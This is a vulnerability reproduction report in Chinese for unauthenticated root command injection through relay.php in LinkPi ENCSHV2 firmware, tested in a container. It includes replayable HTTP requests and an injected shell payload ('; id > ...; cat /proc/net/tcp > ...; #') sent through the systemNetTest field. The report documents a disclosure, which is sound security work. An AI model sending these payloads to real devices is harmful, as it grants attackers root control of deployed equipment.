# VULN-relay-ctx-cmdinj-multi —— LinkPi ENCSHV2 20260930 `relay.php` 多方法未认证命令注入（每个方法独立 sink：`systemNetTest` 等）（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi ENCSHV2（HiSilicon SS524V100，ARM32），固件 build **20260930**
  （镜像 digest：`sha256:004f78aafe395803dc7f1a26a973f927f7bf488f590a992f78c6bea884413cf8`）
- 组件：`/link/webflex/link/relay.php` + `link/ctx/system.php`、`link/ctx/conf.php` 等（与 ENC1 字节一致）
- 根因：
  - `relay.php` 未鉴权即派发 `Link\Api\<class>::<func>`。
  - 同一下派发器下多个方法各自把请求字段拼进 `exec()`：代表 sink `System::systemNetTest` → `exec('ping '.$param.' -c1 -W 1', $output)`（system.php:86/88）；另有 `Conf::updateTimezoneConf`（`exec("cp .../zoneinfo/".$area."/".$city." /etc/localtime")`）、`Conf::setFlipValue`（`exec("fw_setenv flip ".$flip)`）、`System::formatDisk`、`System::tailscale` 等。
- 触发：未认证 `POST /link/relay.php` `class=system` `func=systemNetTest`，`data=127.0.0.1 -c1 -W 1; id > /link/config/net_<x>.txt; ...`。
- 可观察现象（实测）：
  - `systemNetTest` 返回含 ping 输出的 `data` 数组；`GET /config/net_32e2c1cf.txt` 返回 `uid=0(root)`。
  - 注入的 `/proc/net/tcp` 显示来自 192.168.65.1 的 :80 连接。
- 证据：`evidence/VULN-relay-ctx-cmdinj-multi.pcap`（86 帧，sha256 `27d1d60398a089726f533d408f5bafe9116ffafe48d14649900ca849273a9ef7`）、`poc/VULN-relay-ctx-cmdinj-multi.py`、本报告
- 估计严重度：9.8（CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H）

## 2. 前置条件与边界

- 口径：与 `VULN-relay-systemcrontab-cmd-injection`、`VULN-relay-saveconfigfile-filewrite-rce` 相同——同一个未认证入口（relay.php，CVE-2026-155911 入口）下，每个方法各自是一个独立 sink（不同函数、不同 exec 调用点、不同入参字段）。按协调者要求合并为 1 条条目；除特别注明外均在容器内实测（`POST /link/relay.php` 注入 `id > /link/config/<probe>` → `GET /config/<probe>` 200 `uid=0(root)`）。
- 完整同类方法表见同源 ENC1 报告 §2（注意 ENC1 的表格列出大量 `Conf`/`System` 方法；ENCSHV2 的 webflex 与该报告所用的 199 版本在方法面上与 ENC1 字节一致，本轮只重测了代表 sink）。
- 需要的运行状态：仅 nginx + php-fpm（镜像已起），无需 daemon/重启。
- 不依赖登录会话/凭据（除非本条另述）；不能从容器外直接访问 php-fpm（只听容器内 127.0.0.1:9000）。

## 3. 复现环境

- **固件**：`rootfs-encshv2-20260930.zip`（234,676,738 字节，与 HTTP Content-Length 一致，
  下载于 2026-12-20，来源 `http://help.linkpi.cn:5735/upgrade/SS524/rootfs/rootfs-encshv2-20260930.zip`，
  Last-Modified 2026-10-29）
  - zip sha256：`417dc7bd33329b286f9dbe321ab4fd2f00f7cdc314366fded3a9987a3275039e`
  - `rootfs.ext4`（Android sparse ext4 v1.0，chunks=4038，磁盘 441.3 MiB；输出块 256000 × 4096 = 1000 MiB）
    sha256：`2ba575538594c33686076551ee87b848a8d874222cd9540398de2701bc20c23e`
  - sparse→raw（自写 `sparse_to_raw.py`，Android sparse v1.0 解析）后 raw ext4 sha256：`306f3fb6d5998380bfdc7c00b838c66b51d7d534947c349e9b775af9762d9d44`
  - 解包：`debugfs -R "rdump / extracted/rootfs" rootfs.raw`（e2fsprogs 1.47.4，macOS 上 chown 被忽略，
    权限位保留；`var/run/crond.reboot` 原 inode 模式为 000，chmod 644 以便 docker build 读取）
  - Web 文件核对：`/link/webflex` 整棵树与 ENC1 / ENCS1 20260930 **逐字节一致**（`diff -rq` 无差异）；
    `link/webflex/link/relay.php` md5 `49679cccf6860c9d75e3e23e1c1381e7`，
    `link/webflex/link/upgrade.php` md5 `c780e735676a9e0c1e34fc9413516c4f`。
  - 全树核对（`diff -rq`）：ENCSHV2 rootfs 与 **ENCS1 20260930** rootfs 的差异只在 `/link/config*`
    （`board.json` / `board_fpga.json` / `hardware.json` / `hardware_fpga.json` / `config.json` / `group.json`
    / `fac` 及 `default/` 对应副本；新增 `config_fpga.json`、`config_fpga_bak.json`、`.board.json.swp`；
    ENCS1 独有的 `/link/config/led/` 不在本固件）与 `/link/script/developer/.git/{index,logs/HEAD}`；
    `/link/webflex`、`/link/shell`、`/link/bin/*`、`/usr/nginx`、`/usr/php`、`bin/busybox` 均逐字节一致。
    因此 20 条 VULN 的验证结果与 ENCS1 一致（均 PASS）。
- **镜像**：`linkpi-encshv2:20260930`（完整镜像名带配置的 image_prefix，MANIFEST 中为脱敏 tag）
  - 镜像 digest：`sha256:004f78aafe395803dc7f1a26a973f927f7bf488f590a992f78c6bea884413cf8`
  - `FROM scratch`，根为厂商 ext4 rootfs 原样内容；ARM32 二进制用 `qemu-arm-static` 运行；
    `/hostbin/busybox`（arm64 静态）做入口与 healthcheck。
  - 启动方式：`docker run -itdP <image>`（仅发布容器 80/tcp；php-fpm 只听容器内 127.0.0.1:9000，未发布）
  - 厂商二进制与配置未改（与设备 `/link/shell/init/service.sh` 一致）：
    `/usr/php/sbin/php-fpm -R -p /usr/php -c /usr/php/etc/php.ini`；
    `/usr/nginx/sbin/nginx -p /usr/nginx`；入口脚本导出 `LD_LIBRARY_PATH=/usr/qt/lib:/usr/local/lib:/usr/lib`
    （即厂商 `/etc/profile` 的值；php-fpm 8.0.28 为动态链接，缺该变量会找不到 `libonig.so.5`）。
  - 实测服务：nginx/1.22.1 + nginx-http-flv-module **1.2.4**（`/stat` XML
    `<nginx_http_flv_version>1.2.4</nginx_http_flv_version>`）、PHP/8.0.28（响应头）、php-fpm 以 root（`-R`）、
    厂商 BusyBox **v1.31.1**（`/qemu-arm-static /bin/busybox` 自述）。
  - `HEALTHCHECK` 请求 `/login.php` 并要求 200；`verify-image.sh` 实测
    `VERIFY_IMAGE: PASS`（/login.php -> HTTP 200，title LinkPi）。
- **与 ENC1 20260930 的差异**（迁移对照用）：
  1. 芯片 SS524V100（ENC1 为 HI3520DV400）；rootfs 为 ext4（稀疏镜像）而非 UBI；
  2. `/link/webflex`（全部 PHP）与 ENC1 逐字节一致 → Web 层漏洞根因原样存在；
  3. BusyBox 是 **v1.31.1**（ENC1 为 1.20.2），`tar` 拒绝 symlink 成员；
  4. `/link/bin/Monitor` 构建不同（ENCSHV2/ENCS1 的 `RPC::initRPC` 只注册 `remote` 对象，
     `gpio` 对象不存在；`JsonRPCServer::call` 的空指针解引用路径仍在，见 `VULN-jsonrpc-null-deref-dos`）；
  5. 有 `/link/script/`（开发者模式 Web 应用 + 示例工程）与 `/link/bin/Scriptor`、`/link/bin/IT6630`；
     `hardware.json` 的 `gpio.type` 默认为 `sysfs`（ENC1 为 himm 分支）。
- **与 ENCS1 20260930 的差异**（本轮迁移对照）：
  1. `/link/config/` 板级配置不同：`fac=ENCSHV2`、`hardware.interfaceV=[HDMI, SDI]`（ENCS1 只有 SDI）、
     `capability.vo2.chip=gs2972`、`gpio.name=gpio4_2` / `gpio.mux=bspmm 0x170F0008 0x1200` / `gpio.index=34`
     （ENCS1 为 `gpio12_5` / `bspmm 0x10FF0114 0x1001` / `101`）；`board.json` 里 SDI 默认走 `Link` 芯片
     （FPGA 板本 `board_fpga.json` 仍为 `fpga` i2c 0x6a）；`config.json` 输入/输出通道顺序不同（HDMI+SDI）；
  2. 本固件新增 `config_fpga.json`、`config_fpga_bak.json`、`/link/config/.board.json.swp`（vim swap，
     含构建机路径）；ENCS1 有的 `/link/config/led/{config.json,dev.json}` 不在本固件；
  3. `/link/webflex`、`/link/shell`、`/link/bin/*`、`/usr/nginx`、`/usr/php`、BusyBox 1.31.1 等逐字节一致。
- **与真实设备的差异**：设备内核/驱动/视频采集未启动，仅用户态 Web 栈；`192.168.88.88` 别名未复刻；
  容器内未还原 uid/gid（全部 root 运行，不影响）；未启动的 vendor daemon 在各条报告 §4 用 `docker exec`
  按 `init.sh`/`app.sh` 的方式临时拉起（见该条说明）。

- 本轮改动：无（镜像未改，不需要 docker exec / watcher）；触发产生的落盘都是漏洞自身效果。

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_encshv2_20260930 linkpi-encshv2:20260930
PORT=$(docker port linkpi_encshv2_20260930 80/tcp | sed 's/.*://')
# 等 nginx/php 就绪：curl --noproxy '*' -s -o /dev/null -w '%{http_code}' http://127.0.0.1:$PORT/login.php -> 200
bash $KIT/scripts/repro-verify.sh poc/VULN-relay-ctx-cmdinj-multi.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-relay-ctx-cmdinj-multi \
    --capture-port "$PORT" --iface lo0 --timeout 120 --project . --force
# 末行 REPRO_VERIFY: PASS
```

PoC 请求序列（本次运行经 nginx 发布端口实测；`frames` 为 PCAP 帧号）：

| 帧 | 方法/路径 | 状态 | 响应体长度 |
|---|---|---|---|
| 5 | `GET /dashboard.php` | 302 |  |
| 13 | `GET /dashboard.php` | 302 |  |
| 25 | `GET /config/net_32e2c1cf.txt` | 404 | 153 |
| 39 | `POST /link/relay.php` | 200 |  |
| 51 | `GET /config/net_32e2c1cf.txt` | 200 | 39 |
| 63 | `GET /config/net_src_5e5ee778.txt` | 200 | 2550 |
| 79 | `GET /dashboard.php` | 302 |  |

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:<随机端口>`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：对照：未登录访问 Web UI

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-518f8c08ba217d727e3cebfe
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=d03d6653cefa332541de53fe73119f0f; path=/
Location: /login.php
```

### 第 2 步：对照：触发前 `GET /config/net_<hex>.txt` → 404

```http
GET /config/net_32e2c1cf.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-518f8c08ba217d727e3cebfe
Connection: close
```

**关键响应**：

```http
HTTP/1.1 404 Not Found
Content-Type: text/html

<html>
<head><title>404 Not Found</title></head>
<body>
<center><h1>404 Not Found</h1></center>
<hr><center>nginx/1.22.1</center>
</body>
</html>
```

### 第 3 步：触发：未认证 `POST /link/relay.php` → `system/systemNetTest`，`data` 拼 `; id > …; cat /proc/net/tcp > …; #`

```http
POST /link/relay.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 155
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-518f8c08ba217d727e3cebfe
Connection: close

{"url": "system/systemNetTest", "data": "127.0.0.1 -c1 -W 1; id > /link/config/net_32e2c1cf.txt; cat /proc/net/tcp > /link/config/net_src_5e5ee778.txt; #"}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=8e085ed1576b92d39904879e08058835; path=/

{
    "data": [
        "PING 127.0.0.1 (127.0.0.1): 56 data bytes",
        "64 bytes from 127.0.0.1: seq=0 ttl=64 time=0.248 ms",
        "",
        "--- 127.0.0.1 ping statistics ---",
        "1 packets transmitted, 1 packets received, 0% packet loss",
        "round-trip min\/avg\/max = 0.248\/0.248\/0.248 ms"
  …
```

### 第 4 步：读回：`GET /config/net_<hex>.txt` → `uid=0(root)`

```http
GET /config/net_32e2c1cf.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-518f8c08ba217d727e3cebfe
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/plain

uid=0(root) gid=0(root) groups=0(root)
```

### 第 5 步：来源：`GET /config/net_src_<hex>.txt`

```http
GET /config/net_src_5e5ee778.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-518f8c08ba217d727e3cebfe
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/plain

  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode
   7: 0100007F:2328 0100007F:C064 01 00000000:00000008 00:00000000 00000000     0        0 454022483 1 00000000b51b5192 20 4 32 10 -1
   8: 0B0011AC:0050 0141A8C0:D768 01 00000000:00000000 00:00000000 00000000     0        …
```

## 5. 判定依据（证据）

- `evidence/VULN-relay-ctx-cmdinj-multi.pcap`：**86 帧**；sha256 `27d1d60398a089726f533d408f5bafe9116ffafe48d14649900ca849273a9ef7`
- nonce：`RV-518f8c08ba217d727e3cebfe`（MANIFEST 同名；PCAP 原始字节出现 **6** 次，即带 `X-Repro-Nonce` 的请求数）
- 抓包：iface `lo0`，filter `tcp port 57620`（宿主发布端口），状态目录 `~/.cache/vuln-repro-capture/`
- 本次 PoC 检查项（repro-verify 输出，原样）：

| 判定 | 检查项（repro-verify 解析的 PoC 输出） |
|---|---|
| PASS | `control: GET /dashboard.php -> 302 login.php (UI is session gated): HTTP 302 Location='/login.php'` |
| PASS | `control: GET /config/net_32e2c1cf.txt -> 404 before trigger: HTTP 404` |
| PASS | `trigger: POST /link/relay.php system/systemNetTest (data='127.0.0.1 -c1 -W 1; id > /link/config/net_32e2c1cf.txt; cat /proc/net/'): HTTP 200 body[:100]='{\n    "data": [\n        "PING 127.0.0.1 (127.0.0.1): 56 data bytes",\n        "64 bytes from 127.0.0.'` |
| PASS | `verify: GET /config/net_32e2c1cf.txt -> uid=0(root) (exec('ping '.$param.' -c1 -W 1')): HTTP 200 body='uid=0(root) gid=0(root) groups=0(root)'` |
| PASS | `source: injected /proc/net/tcp snapshot shows ESTABLISHED :80 from non-loopback peer: peers=[('172.17.0.11', 80, '192.168.65.1', 55144), ('172.17.0.11', 80, '192.168.65.1', 28248)]` |
| PASS | `control: GET /dashboard.php after trigger -> still 302 (web tier unaffected): HTTP 302 Location='/login.php'` |

- 注：Docker Desktop 的端口转发使宿主侧抓包两端均为 127.0.0.1；容器侧真实来源由 PoC 注入读出的 `/proc/net/tcp` 或 PHP `REMOTE_ADDR` 证明（192.168.65.1，非回环）。

## 6. 对照与判定标准

见 §5 检查项表：对照组（无触发输入时被拒绝/文件不存在）+ 触发 + 可从他处复核的落盘证据（`/link/config/<probe>` 读回 `uid=0(root)` 或 webshell 回显）。HTTP 200 不单独作为成功依据，须有业务体/落盘内容。

## 7. 没测 / 未成功的部分（如实边界）

- 表内每个同类方法未在 ENCSHV2 上逐条重跑（ENS 代码一致，复用 ENC1 的逐条实测记录）。
- **扩展检索**：本轮是多 CVE/多条目迁移轮，不满足 WORKFLOW §8.1「只给一个 CVE 种子」的扩展条件，未运行 `nvd-search.sh`（见本次会话汇总）。
- **宿主环境**：macOS（bash 3.2、无 GNU `timeout`，`preflight.sh` 的 `os`/`bash` 项必然 FAIL；构建目录内放了 `timeout` shim 供 capture 脚本调用）；docker/dumpcap/tshark 可用，动态验证由 `repro-verify.sh` 实际跑通。
- **可疑内容**：固件文件中未发现要求改变流程/泄露文件的指令性文本。

## 8. 参考

- ENC1 同源交付（代码级分析、源码行号、完整同类列表）：`/Users/xuan/SEC/chat/linkpi_enc1_20260930/REPORT-VULN-relay-ctx-cmdinj-multi.md`
